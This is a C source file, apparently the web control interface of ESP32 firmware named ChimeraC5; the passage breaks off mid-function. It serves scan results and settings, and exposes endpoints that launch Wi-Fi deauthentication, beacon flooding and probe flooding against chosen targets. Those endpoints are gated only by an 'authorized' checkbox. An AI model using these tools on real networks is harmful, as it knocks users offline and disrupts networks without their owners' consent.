#include "webui.h"

#include <stdarg.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_chip_info.h"
#include "esp_err.h"
#include "esp_http_server.h"
#include "esp_idf_version.h"
#include "esp_log.h"
#include "esp_system.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "sdkconfig.h"

#include "chimera_led.h"
#include "chimera_mac.h"
#include "chimera_radio.h"
#include "chimera_settings.h"
#include "chimera_tool.h"
#include "chimera_version.h"
#include "mod_authflood.h"
#include "mod_beacon.h"
#include "mod_ble_scan.h"
#include "mod_ble_spam.h"
#include "mod_ble_extra.h"
#include "mod_spectrum.h"
#include "mod_deauth.h"
#include "mod_evilportal.h"
#include "mod_monitor.h"
#include "mod_probeflood.h"
#include "mod_scan.h"
#include "radio_core.h"
#include "sysmon.h"

static const char *TAG = "webui";
static httpd_handle_t s_server = NULL;
static char s_ap_ssid[33];
static char s_ap_auth_name[16];

/* 由 EMBED_FILES 生成的符号（IDF 5.5 不带 www_ 前缀） */
extern const char _binary_index_html_start[];
extern const char _binary_index_html_end[];
extern const char _binary_style_css_start[];
extern const char _binary_style_css_end[];
extern const char _binary_app_js_start[];
extern const char _binary_app_js_end[];
extern const char _binary_chimera_ctl_py_start[];
extern const char _binary_chimera_ctl_py_end[];
extern const char _binary_desktop_readme_txt_start[];
extern const char _binary_desktop_readme_txt_end[];

/* ---------------- 通用小工具 ---------------- */

/* 按 JSON 字符串规则转义（输出缓冲区需 >= 输入长度 * 6 + 1） */
static void json_escape(const char *in, char *out, size_t out_len)
{
    size_t o = 0;
    for (size_t i = 0; in[i] != '\0' && o + 7 < out_len; i++) {
        unsigned char c = (unsigned char)in[i];
        if (c == '"' || c == '\\') {
            out[o++] = '\\';
            out[o++] = (char)c;
        } else if (c < 0x20 || c == 0x7f) {
            o += (size_t)snprintf(out + o, out_len - o, "\\u%04x", c);
        } else {
            out[o++] = (char)c;
        }
    }
    out[o] = '\0';
}

static void copy_str(char *dst, size_t dst_size, const char *src)
{
    size_t n = strnlen(src, dst_size - 1);
    memcpy(dst, src, n);
    dst[n] = '\0';
}

static bool valid_ascii(const char *s, bool allow_empty)
{
    if (s[0] == '\0') {
        return allow_empty;
    }
    for (const char *p = s; *p != '\0'; p++) {
        unsigned char c = (unsigned char)*p;
        if (c < 0x20 || c > 0x7e || c == '"' || c == '\\') {
            return false;
        }
    }
    return true;
}

static int hexval(char c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

/* 从 application/x-www-form-urlencoded 的 body 中取 key 对应的值（URL 解码） */
static bool form_get(const char *body, const char *key, char *out, size_t out_len)
{
    size_t klen = strlen(key);
    const char *p = body;

    while (p != NULL && *p != '\0') {
        const char *end = strchr(p, '&');
        size_t seg_len = (end != NULL) ? (size_t)(end - p) : strlen(p);
        if (seg_len > klen && strncmp(p, key, klen) == 0 && p[klen] == '=') {
            const char *v = p + klen + 1;
            size_t vlen = seg_len - klen - 1;
            size_t o = 0;
            for (size_t i = 0; i < vlen && o + 1 < out_len; i++) {
                char c = v[i];
                if (c == '+') {
                    out[o++] = ' ';
                } else if (c == '%' && i + 2 < vlen) {
                    int hi = hexval(v[i + 1]);
                    int lo = hexval(v[i + 2]);
                    if (hi >= 0 && lo >= 0) {
                        out[o++] = (char)((hi << 4) | lo);
                        i += 2;
                    } else {
                        out[o++] = c;
                    }
                } else {
                    out[o++] = c;
                }
            }
            out[o] = '\0';
            return true;
        }
        p = (end != NULL) ? end + 1 : NULL;
    }
    return false;
}

/* 把整个请求体读进 buf（含结尾 NUL）；失败或超长返回负值 */
static int read_body(httpd_req_t *req, char *buf, size_t buf_size)
{
    if (req->content_len >= buf_size) {
        return -1;
    }
    size_t total = 0;
    while (total < req->content_len) {
        int r = httpd_req_recv(req, buf + total, req->content_len - total);
        if (r == HTTPD_SOCK_ERR_TIMEOUT) {
            continue;
        }
        if (r <= 0) {
            return -2;
        }
        total += (size_t)r;
    }
    buf[total] = '\0';
    return (int)total;
}

static void drain_body(httpd_req_t *req)
{
    char drain[64];
    size_t left = req->content_len;
    while (left > 0) {
        int r = httpd_req_recv(req, drain, left < sizeof(drain) ? left : sizeof(drain));
        if (r <= 0) {
            break;
        }
        left -= (size_t)r;
    }
}

/* ---------------- 分块 JSON 写出器（聚合成大块再发，减少 chunk 调用） ---------------- */

typedef struct {
    httpd_req_t *req;
    char buf[768];
    size_t len;
} cw_t;

static void cw_flush(cw_t *w)
{
    if (w->len > 0) {
        httpd_resp_send_chunk(w->req, w->buf, w->len);
        w->len = 0;
    }
}

static void cw_append(cw_t *w, const char *s, size_t n)
{
    if (n >= sizeof(w->buf)) {
        cw_flush(w);
        httpd_resp_send_chunk(w->req, s, n);
        return;
    }
    if (w->len + n > sizeof(w->buf) - 1) {
        cw_flush(w);
    }
    memcpy(w->buf + w->len, s, n);
    w->len += n;
}

static void cw_printf(cw_t *w, const char *fmt, ...)
{
    char tmp[512];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(tmp, sizeof(tmp), fmt, ap);
    va_end(ap);
    if (n <= 0) {
        return;
    }
    if ((size_t)n >= sizeof(tmp)) {
        n = (int)(sizeof(tmp) - 1);
    }
    cw_append(w, tmp, (size_t)n);
}

static void cw_begin(cw_t *w, httpd_req_t *req, const char *type)
{
    w->req = req;
    w->len = 0;
    httpd_resp_set_type(req, type);
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
}

static void cw_end_json(cw_t *w)
{
    cw_printf(w, "}");
    cw_flush(w);
    httpd_resp_send_chunk(w->req, NULL, 0);
}

/* ---------------- 静态页面 ---------------- */

static esp_err_t serve_embedded(httpd_req_t *req, const char *start, const char *end,
                                const char *type, const char *cache_ctl)
{
    httpd_resp_set_type(req, type);
    httpd_resp_set_hdr(req, "Cache-Control", cache_ctl);
    return httpd_resp_send(req, start, (ssize_t)(end - start));
}

static esp_err_t index_get(httpd_req_t *req)
{
    /* HTML 每次取最新（里面有 ?v= 版本号），CSS/JS 走长缓存 */
    return serve_embedded(req, _binary_index_html_start, _binary_index_html_end,
                          "text/html; charset=utf-8", "no-cache");
}

static esp_err_t css_get(httpd_req_t *req)
{
    return serve_embedded(req, _binary_style_css_start, _binary_style_css_end,
                          "text/css; charset=utf-8", "public, max-age=3600");
}

static esp_err_t js_get(httpd_req_t *req)
{
    return serve_embedded(req, _binary_app_js_start, _binary_app_js_end,
                          "application/javascript; charset=utf-8", "public, max-age=3600");
}

static esp_err_t favicon_get(httpd_req_t *req)
{
    httpd_resp_set_status(req, "204 No Content");
    return httpd_resp_send(req, NULL, 0);
}

/* ---------------- 系统状态 API（顶部状态栏：CPU / 内存） ---------------- */

static esp_err_t sysinfo_get(httpd_req_t *req)
{
    sysmon_info_t m;
    sysmon_get(&m);
    char buf[400];
    int temp_x10 = (int)m.temp_c_x10;
    bool temp_ok = (m.temp_c_x10 != INT16_MIN);
    int n = snprintf(buf, sizeof(buf),
                     "{\"cpu\":%u,\"mem_used\":%u,\"mem_total\":%lu,\"mem_free\":%lu,"
                     "\"heap_free\":%lu,\"heap_min\":%lu,\"largest\":%lu,"
                     "\"uptime\":%lu,\"tasks\":%u,\"cpu_mhz\":%d,\"temp_ok\":%s,\"temp_c\":\"%d.%d\"}",
                     (unsigned)m.cpu_pct, (unsigned)m.mem_used_pct,
                     (unsigned long)m.mem_total, (unsigned long)m.mem_free,
                     (unsigned long)m.heap_free, (unsigned long)m.heap_min,
                     (unsigned long)m.largest_block, (unsigned long)m.uptime_s,
                     (unsigned)m.task_count, CONFIG_ESP_DEFAULT_CPU_FREQ_MHZ,
                     temp_ok ? "true" : "false", temp_x10 / 10, abs(temp_x10 % 10));
    if (n <= 0 || n >= (int)sizeof(buf)) {
        return httpd_resp_send_500(req);
    }
    httpd_resp_set_type(req, "application/json");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, buf, n);
}

/* ---------------- Wi-Fi 扫描 API ---------------- */

static esp_err_t results_get(httpd_req_t *req)
{
    cw_t w;
    cw_begin(&w, req, "application/json");

    int count = mod_scan_result_count();
    cw_printf(&w, "{\"running\":%s,\"done\":%s,\"count\":%d,\"aps\":[",
              mod_scan_is_running() ? "true" : "false",
              mod_scan_is_done() ? "true" : "false", count);

    const mod_scan_result_t *rs = mod_scan_results();
    for (int i = 0; i < count; i++) {
        char ssid[33 * 6 + 1];
        json_escape(rs[i].ssid, ssid, sizeof(ssid));
        cw_printf(&w, "%s{\"band\":\"%s\",\"ch\":%u,"
                      "\"bssid\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                      "\"ssid\":\"%s\",\"rssi\":%d,\"auth\":\"%s\","
                      "\"wpa3\":%s,\"owe\":%s}",
                  (i > 0) ? "," : "",
                  rs[i].band ? "5g" : "2.4g",
                  (unsigned)rs[i].channel,
                  rs[i].bssid[0], rs[i].bssid[1], rs[i].bssid[2],
                  rs[i].bssid[3], rs[i].bssid[4], rs[i].bssid[5],
                  ssid, (int)rs[i].rssi, mod_scan_auth_name(rs[i].authmode),
                  mod_scan_auth_is_wpa3(rs[i].authmode) ? "true" : "false",
                  mod_scan_auth_is_owe(rs[i].authmode) ? "true" : "false");
    }

    cw_printf(&w, "]");   /* 关闭 "aps":[ ... 数组；cw_end_json 只补最外层的 '}' */
    cw_end_json(&w);
    return ESP_OK;
}

/* 触发一个非阻塞工具（等价的串口命令：run <tool>） */
static esp_err_t tool_start(httpd_req_t *req, const char *tool_name)
{
    drain_body(req);

    const chimera_tool_t *tool = chimera_tool_find(tool_name);
    esp_err_t err = (tool != NULL && tool->run != NULL) ? tool->run(0, NULL) : ESP_ERR_NOT_FOUND;

    httpd_resp_set_type(req, "application/json");
    if (err == ESP_OK) {
        return httpd_resp_sendstr(req, "{\"ok\":true}");
    }
    if (err == ESP_ERR_INVALID_STATE) {
        httpd_resp_set_status(req, "409 Conflict");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"already running\"}");
    }
    if (err == ESP_ERR_NOT_FOUND) {
        httpd_resp_set_status(req, "404 Not Found");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"no such tool\"}");
    }
    httpd_resp_set_status(req, "500 Internal Server Error");
    return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"start failed\"}");
}

static esp_err_t tool_stop(httpd_req_t *req, const char *tool_name)
{
    drain_body(req);

    const chimera_tool_t *tool = chimera_tool_find(tool_name);
    esp_err_t err = (tool != NULL && tool->stop != NULL) ? tool->stop() : ESP_ERR_NOT_FOUND;

    httpd_resp_set_type(req, "application/json");
    if (err == ESP_OK) {
        return httpd_resp_sendstr(req, "{\"ok\":true}");
    }
    httpd_resp_set_status(req, "500 Internal Server Error");
    return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"stop failed\"}");
}

static esp_err_t scan_post(httpd_req_t *req)
{
    return tool_start(req, "wifi.scan");
}

static esp_err_t scan_stop_post(httpd_req_t *req)
{
    return tool_stop(req, "wifi.scan");
}

/* ---------------- BLE 扫描 API ---------------- */

static esp_err_t ble_results_get(httpd_req_t *req)
{
    cw_t w;
    cw_begin(&w, req, "application/json");

    int count = mod_ble_result_count();
    cw_printf(&w, "{\"running\":%s,\"done\":%s,\"count\":%d,\"devs\":[",
              mod_ble_is_running() ? "true" : "false",
              mod_ble_is_done() ? "true" : "false", count);

    const mod_ble_result_t *rs = mod_ble_results();
    for (int i = 0; i < count; i++) {
        char name[33 * 6 + 1];
        json_escape(rs[i].name, name, sizeof(name));
        cw_printf(&w, "%s{\"addr\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                      "\"type\":%u,\"rssi\":%d,\"name\":\"%s\"}",
                  (i > 0) ? "," : "",
                  rs[i].addr[5], rs[i].addr[4], rs[i].addr[3],
                  rs[i].addr[2], rs[i].addr[1], rs[i].addr[0],
                  (unsigned)rs[i].addr_type, (int)rs[i].rssi, name);
    }

    cw_printf(&w, "]");   /* 关闭 "devs":[ ... 数组；cw_end_json 只补最外层的 '}' */
    cw_end_json(&w);
    return ESP_OK;
}

static esp_err_t ble_scan_post(httpd_req_t *req)
{
    return tool_start(req, "ble.scan");
}

static esp_err_t ble_stop_post(httpd_req_t *req)
{
    return tool_stop(req, "ble.scan");
}

/* ---------------- 设置 API（NVS 持久化） ---------------- */

static esp_err_t settings_get(httpd_req_t *req)
{
    chimera_settings_t cfg;
    chimera_settings_load(&cfg);

    char ssid_esc[33 * 6 + 1];
    char pass_esc[65 * 6 + 1];
    char active_esc[33 * 6 + 1];
    json_escape(cfg.ap_ssid, ssid_esc, sizeof(ssid_esc));
    json_escape(cfg.ap_pass, pass_esc, sizeof(pass_esc));
    json_escape(s_ap_ssid, active_esc, sizeof(active_esc));

    char buf[1792];
    int n = snprintf(buf, sizeof(buf),
                     "{\"ap_ssid\":\"%s\",\"ap_pass\":\"%s\",\"ap_auth\":\"%s\","
                     "\"ap_channel\":%u,\"ap_max_conn\":%u,\"ap_hidden\":%u,"
                     "\"scan_active\":%u,\"scan_show_hidden\":%u,"
                     "\"scan_min_ms\":%u,\"scan_max_ms\":%u,"
                     "\"ble_scan_sec\":%u,\"ui_lang\":\"%s\",\"ui_refresh_ms\":%u,"
                     "\"deauth_burst\":%u,\"deauth_interval_ms\":%u,\"deauth_reason\":%u,\"deauth_rot\":%u,"
                     "\"beacon_interval_ms\":%u,\"beacon_rsn\":%u,\"ble_spam_ms\":%u,\"led_bright\":%u,\"boot_scan\":%u,"
                     "\"thr_c\":%u,\"stp_c\":%u,"
                     "\"active_ap_ssid\":\"%s\",\"active_ap_auth\":\"%s\"}",
                     ssid_esc, pass_esc, cfg.ap_auth,
                     (unsigned)cfg.ap_channel, (unsigned)cfg.ap_max_conn, (unsigned)cfg.ap_hidden,
                     (unsigned)cfg.scan_active, (unsigned)cfg.scan_show_hidden,
                     (unsigned)cfg.scan_min_ms, (unsigned)cfg.scan_max_ms,
                     (unsigned)cfg.ble_scan_sec, cfg.ui_lang, (unsigned)cfg.ui_refresh_ms,
                     (unsigned)cfg.deauth_burst, (unsigned)cfg.deauth_interval_ms,
                     (unsigned)cfg.deauth_reason, (unsigned)cfg.deauth_rot, (unsigned)cfg.beacon_interval_ms,
                     (unsigned)cfg.beacon_rsn,
                     (unsigned)cfg.ble_spam_ms, (unsigned)cfg.led_bright, (unsigned)cfg.boot_scan,
                     (unsigned)cfg.thermal_throttle, (unsigned)cfg.thermal_stop,
                     active_esc, s_ap_auth_name);
    if (n <= 0 || n >= (int)sizeof(buf)) {
        return httpd_resp_send_500(req);
    }
    httpd_resp_set_type(req, "application/json");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    return httpd_resp_send(req, buf, n);
}

typedef enum { F_U8, F_U16, F_BOOL } field_type_t;

/* 查找并校验整数字段；字段不存在返回 NULL，合法则写入 dst，非法返回 key */
static const char *apply_num(const char *body, const char *key, long min, long max,
                             field_type_t type, void *dst)
{
    char val[32];
    if (!form_get(body, key, val, sizeof(val))) {
        return NULL;
    }
    char *end = NULL;
    long v = strtol(val, &end, 10);
    if (val[0] == '\0' || end == val || *end != '\0' || v < min || v > max) {
        return key;
    }
    if (type == F_U8) {
        *(uint8_t *)dst = (uint8_t)v;
    } else if (type == F_U16) {
        *(uint16_t *)dst = (uint16_t)v;
    } else {
        *(uint8_t *)dst = (v != 0) ? 1 : 0;
    }
    return NULL;
}

static esp_err_t settings_post(httpd_req_t *req)
{
    /* 所有设置项一起 URL 编码提交；最长 SSID(31)/密码(63) 含需转义的可见字符时
     * 编码后 body 可超过 512（实测估算最坏约 608B），v0.15.1 起放宽到 1024。 */
    char body[1024];
    int r = read_body(req, body, sizeof(body));
    httpd_resp_set_type(req, "application/json");

    if (r == -1) {
        httpd_resp_set_status(req, "413 Payload Too Large");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"body too large\"}");
    }
    if (r < 0) {
        httpd_resp_set_status(req, "400 Bad Request");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"recv failed\"}");
    }

    chimera_settings_t cfg;
    chimera_settings_load(&cfg);
    chimera_settings_t old_cfg = cfg;

    const char *bad = NULL;
    char val[96];

    if (form_get(body, "ap_ssid", val, sizeof(val))) {
        if (strlen(val) > 31 || !valid_ascii(val, true)) {
            bad = "ap_ssid";
        } else {
            copy_str(cfg.ap_ssid, sizeof(cfg.ap_ssid), val);
        }
    }
    if (bad == NULL && form_get(body, "ap_pass", val, sizeof(val))) {
        size_t l = strlen(val);
        if (l < 8 || l > 63 || !valid_ascii(val, false)) {
            bad = "ap_pass";
        } else {
            copy_str(cfg.ap_pass, sizeof(cfg.ap_pass), val);
        }
    }
    if (bad == NULL && form_get(body, "ap_auth", val, sizeof(val))) {
        radio_ap_auth_t auth;
        if (!radio_core_ap_auth_from_name(val, &auth)) {
            bad = "ap_auth";
        } else {
            copy_str(cfg.ap_auth, sizeof(cfg.ap_auth), radio_core_ap_auth_name(auth));
        }
    }
    if (bad == NULL && form_get(body, "ui_lang", val, sizeof(val))) {
        if (strcmp(val, "zh") != 0 && strcmp(val, "en") != 0 && strcmp(val, "ja") != 0) {
            bad = "ui_lang";
        } else {
            copy_str(cfg.ui_lang, sizeof(cfg.ui_lang), val);
        }
    }

    if (bad == NULL) bad = apply_num(body, "ap_channel", 1, 13, F_U8, &cfg.ap_channel);
    if (bad == NULL) bad = apply_num(body, "ap_max_conn", 1, 4, F_U8, &cfg.ap_max_conn);
    if (bad == NULL) bad = apply_num(body, "ap_hidden", 0, 1, F_BOOL, &cfg.ap_hidden);
    if (bad == NULL) bad = apply_num(body, "scan_active", 0, 1, F_BOOL, &cfg.scan_active);
    if (bad == NULL) bad = apply_num(body, "scan_show_hidden", 0, 1, F_BOOL, &cfg.scan_show_hidden);
    if (bad == NULL) bad = apply_num(body, "scan_min_ms", 20, 500, F_U16, &cfg.scan_min_ms);
    if (bad == NULL) bad = apply_num(body, "scan_max_ms", 40, 1000, F_U16, &cfg.scan_max_ms);
    if (bad == NULL) bad = apply_num(body, "ble_scan_sec", 2, 60, F_U16, &cfg.ble_scan_sec);
    if (bad == NULL) bad = apply_num(body, "ui_refresh_ms", 500, 5000, F_U16, &cfg.ui_refresh_ms);
    if (bad == NULL) bad = apply_num(body, "deauth_burst", 1, 32, F_U8, &cfg.deauth_burst);
    if (bad == NULL) bad = apply_num(body, "deauth_interval_ms", 10, 2000, F_U16, &cfg.deauth_interval_ms);
    if (bad == NULL) bad = apply_num(body, "deauth_reason", 1, 127, F_U8, &cfg.deauth_reason);
    if (bad == NULL) bad = apply_num(body, "deauth_rot", 0, 1, F_BOOL, &cfg.deauth_rot);
    if (bad == NULL) bad = apply_num(body, "beacon_interval_ms", 10, 1000, F_U16, &cfg.beacon_interval_ms);
    if (bad == NULL) bad = apply_num(body, "beacon_rsn", 0, 1, F_BOOL, &cfg.beacon_rsn);
    if (bad == NULL) bad = apply_num(body, "ble_spam_ms", 10, 1000, F_U16, &cfg.ble_spam_ms);
    if (bad == NULL) bad = apply_num(body, "led_bright", 0, 100, F_U8, &cfg.led_bright);
    if (bad == NULL) bad = apply_num(body, "boot_scan", 0, 1, F_BOOL, &cfg.boot_scan);
    if (bad == NULL) bad = apply_num(body, "thr_c", 20, 100, F_U8, &cfg.thermal_throttle);
    if (bad == NULL) bad = apply_num(body, "stp_c", 21, 110, F_U8, &cfg.thermal_stop);

    if (bad == NULL && cfg.scan_max_ms < cfg.scan_min_ms) {
        bad = "scan_max_ms<scan_min_ms";
    }
    if (bad == NULL && cfg.thermal_stop <= cfg.thermal_throttle) {
        bad = "stp_c<=thr_c";
    }
    if (bad != NULL) {
        char resp[128];
        snprintf(resp, sizeof(resp), "{\"ok\":false,\"err\":\"invalid: %s\"}", bad);
        httpd_resp_set_status(req, "400 Bad Request");
        return httpd_resp_sendstr(req, resp);
    }

    esp_err_t err = chimera_settings_save(&cfg);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "save settings failed: %s", esp_err_to_name(err));
        httpd_resp_set_status(req, "500 Internal Server Error");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"nvs save failed\"}");
    }

    /* LED 亮度立即生效 */
    chimera_led_set_brightness(cfg.led_bright);

    /*
     * v0.7.0 热点切换优化：AP 相关设置改了就立即重配 AP（无需重启），
     * 仅在射频被其他任务占用时延后（任务结束/重启后生效）。
     */
    bool ap_changed = strcmp(old_cfg.ap_ssid, cfg.ap_ssid) != 0 ||
                      strcmp(old_cfg.ap_pass, cfg.ap_pass) != 0 ||
                      strcmp(old_cfg.ap_auth, cfg.ap_auth) != 0 ||
                      old_cfg.ap_channel != cfg.ap_channel ||
                      old_cfg.ap_max_conn != cfg.ap_max_conn ||
                      old_cfg.ap_hidden != cfg.ap_hidden;
    bool ap_applied = false;
    if (ap_changed && chimera_radio_owner() == NULL) {
        if (radio_core_restore_default_ap() == ESP_OK) {
            ap_applied = true;
            /* 更新 /api/settings 里展示的当前生效 SSID / 加密方式 */
            uint8_t mac[6] = {0};
            esp_wifi_get_mac(WIFI_IF_STA, mac);
            char auto_ssid[24];
            snprintf(auto_ssid, sizeof(auto_ssid), "ChimeraC5-%02X%02X", mac[4], mac[5]);
            snprintf(s_ap_ssid, sizeof(s_ap_ssid), "%s", cfg.ap_ssid[0] ? cfg.ap_ssid : auto_ssid);
            snprintf(s_ap_auth_name, sizeof(s_ap_auth_name), "%s", cfg.ap_auth);
        }
    }
    return httpd_resp_sendstr(req, ap_applied
        ? "{\"ok\":true,\"reboot_required\":false,\"ap_applied\":true}"
        : "{\"ok\":true,\"reboot_required\":true,\"ap_applied\":false}");
}

static esp_err_t settings_reset_post(httpd_req_t *req)
{
    drain_body(req);
    chimera_settings_t cfg;
    chimera_settings_defaults(&cfg);

    httpd_resp_set_type(req, "application/json");
    esp_err_t err = chimera_settings_save(&cfg);
    if (err != ESP_OK) {
        httpd_resp_set_status(req, "500 Internal Server Error");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"nvs save failed\"}");
    }
    return httpd_resp_sendstr(req, "{\"ok\":true,\"reboot_required\":true}");
}

/* ---------------- 设备信息 / 重启 ---------------- */

static esp_err_t info_get(httpd_req_t *req)
{
    uint8_t sta_mac[6] = {0};
    uint8_t ap_mac[6] = {0};
    esp_wifi_get_mac(WIFI_IF_STA, sta_mac);
    esp_wifi_get_mac(WIFI_IF_AP, ap_mac);
    esp_chip_info_t chip;
    esp_chip_info(&chip);
    sysmon_info_t m;
    sysmon_get(&m);
    char active_esc[33 * 6 + 1];
    json_escape(s_ap_ssid, active_esc, sizeof(active_esc));

    cw_t w;
    cw_begin(&w, req, "application/json");

    cw_printf(&w, "{\"name\":\"ChimeraC5\",\"version\":\"%s\",\"target\":\"%s\",\"idf\":\"%s\",",
              CHIMERA_VERSION_FULL, CONFIG_IDF_TARGET, esp_get_idf_version());
    cw_printf(&w, "\"chip_rev\":%u,\"cores\":%u,\"mac\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                  "\"ap_mac\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                  "\"ap_ssid\":\"%s\",\"ap_auth\":\"%s\",",
              (unsigned)chip.revision, (unsigned)chip.cores,
              sta_mac[0], sta_mac[1], sta_mac[2], sta_mac[3], sta_mac[4], sta_mac[5],
              ap_mac[0], ap_mac[1], ap_mac[2], ap_mac[3], ap_mac[4], ap_mac[5],
              active_esc, s_ap_auth_name);
    cw_printf(&w, "\"free_heap\":%lu,\"min_heap\":%lu,\"largest\":%lu,"
                  "\"tasks\":%u,\"uptime\":%lu,\"tools\":[",
              (unsigned long)m.heap_free, (unsigned long)m.heap_min,
              (unsigned long)m.largest_block, (unsigned)m.task_count,
              (unsigned long)m.uptime_s);

    int count = chimera_tool_count();
    bool first = true;
    for (int i = 0; i < count; i++) {
        const chimera_tool_t *t = chimera_tool_get(i);
        if (t == NULL) {
            continue;
        }
        char summary[256];
        json_escape(t->summary, summary, sizeof(summary));
        cw_printf(&w, "%s{\"name\":\"%s\",\"summary\":\"%s\",\"category\":%d,\"caps\":%u}",
                  first ? "" : ",", t->name, summary,
                  (int)t->category, (unsigned)t->caps);
        first = false;
    }

    cw_printf(&w, "]}");
    cw_flush(&w);
    httpd_resp_send_chunk(w.req, NULL, 0);
    return ESP_OK;
}

static esp_err_t reboot_post(httpd_req_t *req)
{
    drain_body(req);
    httpd_resp_set_type(req, "application/json");
    httpd_resp_set_hdr(req, "Cache-Control", "no-store");
    httpd_resp_sendstr(req, "{\"ok\":true}");
    /* 给 HTTP 响应留出发送时间，然后重启 */
    vTaskDelay(pdMS_TO_TICKS(300));
    esp_restart();
    return ESP_OK;
}


/* ---------------- 攻击 / 测试工具 API（仅授权网络） ---------------- */

static esp_err_t reply_bad(httpd_req_t *req, const char *what)
{
    char resp[160];
    snprintf(resp, sizeof(resp), "{\"ok\":false,\"err\":\"bad or missing: %s\"}", what);
    httpd_resp_set_status(req, "400 Bad Request");
    return httpd_resp_sendstr(req, resp);
}

static esp_err_t reply_forbidden(httpd_req_t *req)
{
    httpd_resp_set_status(req, "403 Forbidden");
    return httpd_resp_sendstr(req,
        "{\"ok\":false,\"err\":\"authorization required: 仅限自有或已获书面授权的网络，请先勾选授权确认\"}");
}

static esp_err_t reply_err(httpd_req_t *req, esp_err_t err)
{
    httpd_resp_set_type(req, "application/json");
    if (err == ESP_OK) {
        return httpd_resp_sendstr(req, "{\"ok\":true}");
    }
    if (err == ESP_ERR_INVALID_STATE) {
        httpd_resp_set_status(req, "409 Conflict");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"busy: radio in use or already running\"}");
    }
    char resp[128];
    snprintf(resp, sizeof(resp), "{\"ok\":false,\"err\":\"%s\"}", esp_err_to_name(err));
    httpd_resp_set_status(req, "400 Bad Request");
    return httpd_resp_sendstr(req, resp);
}

static esp_err_t attack_start_post(httpd_req_t *req)
{
    char body[384];
    int r = read_body(req, body, sizeof(body));
    httpd_resp_set_type(req, "application/json");
    if (r == -1) {
        httpd_resp_set_status(req, "413 Payload Too Large");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"body too large\"}");
    }
    if (r < 0) {
        httpd_resp_set_status(req, "400 Bad Request");
        return httpd_resp_sendstr(req, "{\"ok\":false,\"err\":\"recv failed\"}");
    }

    char tool[16];
    if (!form_get(body, "tool", tool, sizeof(tool))) {
        return reply_bad(req, "tool");
    }
    char authv[8] = "";
    bool authorized = form_get(body, "authorized", authv, sizeof(authv)) && strcmp(authv, "1") == 0;

    char val[64];
    char val2[64];

    if (strcmp(tool, "spectrum") == 0) {
        long secs = 30;
        if (form_get(body, "secs", val, sizeof(val))) secs = strtol(val, NULL, 10);
        if (secs < 0 || secs > 3600) {
            return reply_bad(req, "secs");
        }
        mod_spectrum_configure((uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.spectrum");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "deauth") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        uint8_t bssid[6], client[6];
        if (!form_get(body, "bssid", val, sizeof(val)) || !chimera_mac_parse(val, bssid)) {
            return reply_bad(req, "bssid");
        }
        long ch = 1, band = 0, secs = 30;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (form_get(body, "band", val, sizeof(val))) band = strtol(val, NULL, 10);
        if (form_get(body, "secs", val, sizeof(val))) secs = strtol(val, NULL, 10);
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)(band ? 1 : 0), (uint8_t)ch)) {
            return reply_bad(req, "ch/band");
        }
        if (secs < 0 || secs > 3600) {
            return reply_bad(req, "secs");
        }
        bool has_client = false;
        if (form_get(body, "client", val, sizeof(val)) && val[0] != '\0') {
            if (!chimera_mac_parse(val, client)) {
                return reply_bad(req, "client");
            }
            has_client = true;
        }
        mod_deauth_configure(bssid, (uint8_t)ch, band ? 1 : 0, has_client ? client : NULL, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.deauth");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "beacon") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        long ch = 6, mode = 0, interval = 50, secs = 30;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (form_get(body, "mode", val, sizeof(val))) mode = strtol(val, NULL, 10);
        if (form_get(body, "interval", val, sizeof(val))) interval = strtol(val, NULL, 10);
        if (form_get(body, "secs", val, sizeof(val))) secs = strtol(val, NULL, 10);
        /* v0.16.3：Beacon 支持 5G（1-14 或 32-177） */
        if (ch < 1 || ch > 177 || !radio_core_channel_valid((radio_band_t)(ch >= 32 ? 1 : 0), (uint8_t)ch) ||
            (mode != 0 && mode != 1) ||
            interval < 10 || interval > 1000 || secs < 0 || secs > 3600) {
            return reply_bad(req, "beacon params");
        }
        mod_beacon_configure((uint8_t)ch, (uint8_t)mode, (uint16_t)interval, (uint16_t)secs);
        const chimera_tool_t *t = chimera_tool_find("wifi.beacon");
        return reply_err(req, t != NULL ? t->run(0, NULL) : ESP_ERR_NOT_FOUND);
    }

    if (strcmp(tool, "probeflood") == 0) {
        if (!authorized) {
            return reply_forbidden(req);
        }
        long ch = 6, mode = 0, interval = 10, secs = 30;
        if (form_get(body, "ch", val, sizeof(val))) ch = strtol(val, NULL, 10);
        if (form_get(body, "mode", val, sizeof(val))) mode = strtol(val, NULL, 10);
